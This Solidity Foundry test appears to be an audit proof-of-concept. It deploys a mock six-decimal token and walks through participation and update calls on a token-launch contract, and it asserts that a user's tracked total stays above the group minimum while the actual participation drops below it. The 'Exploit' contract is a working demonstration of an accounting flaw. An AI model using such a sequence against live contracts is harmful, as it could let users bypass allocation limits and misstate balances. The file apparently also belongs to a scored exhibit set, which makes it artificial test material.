// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract SixDecimalsToken_191_L11_r1 {
    string public name = "USDC6";
    string public symbol = "USDC6";
    uint8 public decimals = 6;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            allowance[from][msg.sender] = allowed - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_191_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        SixDecimalsToken_191_L11_r1 token6 = new SixDecimalsToken_191_L11_r1();
        _measureToken(address(token6));

        bytes32 groupId = keccak256("group6");
        bytes32 userId = keccak256("user6");
        bytes32 partId = keccak256("part6");
        bytes32 newPartId = keccak256("part6new");

        _createGroup(groupId, address(token6));
        token6.mint(user1, 1000e6);

        _participate(groupId, userId, partId, address(token6), 50e18);

        _attacker(user1);
        _update(groupId, userId, partId, newPartId, address(token6), 35e18);

        ParticipationInfo memory info = launch.getParticipationInfo(newPartId);
        uint256 tracked = launch.getUserTokensByLaunchGroup(groupId, userId);

        assertLt(info.tokenAmount, 40e18, "participation should be below min");
        assertGt(tracked, 40e18, "tracked tokens should still appear above min");
    }

    function _createGroup(bytes32 groupId, address token) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2 * 10 ** 6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 40e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(groupId, token, cfg, settings);
    }

    function _participate(
        bytes32 groupId,
        bytes32 userId,
        bytes32 partId,
        address token,
        uint256 tokenAmount
    ) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: token,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(groupId, token, tokenAmount);

        vm.startPrank(user1);
        SixDecimalsToken_191_L11_r1(token).approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(
        bytes32 groupId,
        bytes32 userId,
        bytes32 prevId,
        bytes32 newId,
        address token,
        uint256 newTokenAmount
    ) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: token,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user1);
        launch.updateParticipation(req, sig);
    }
}
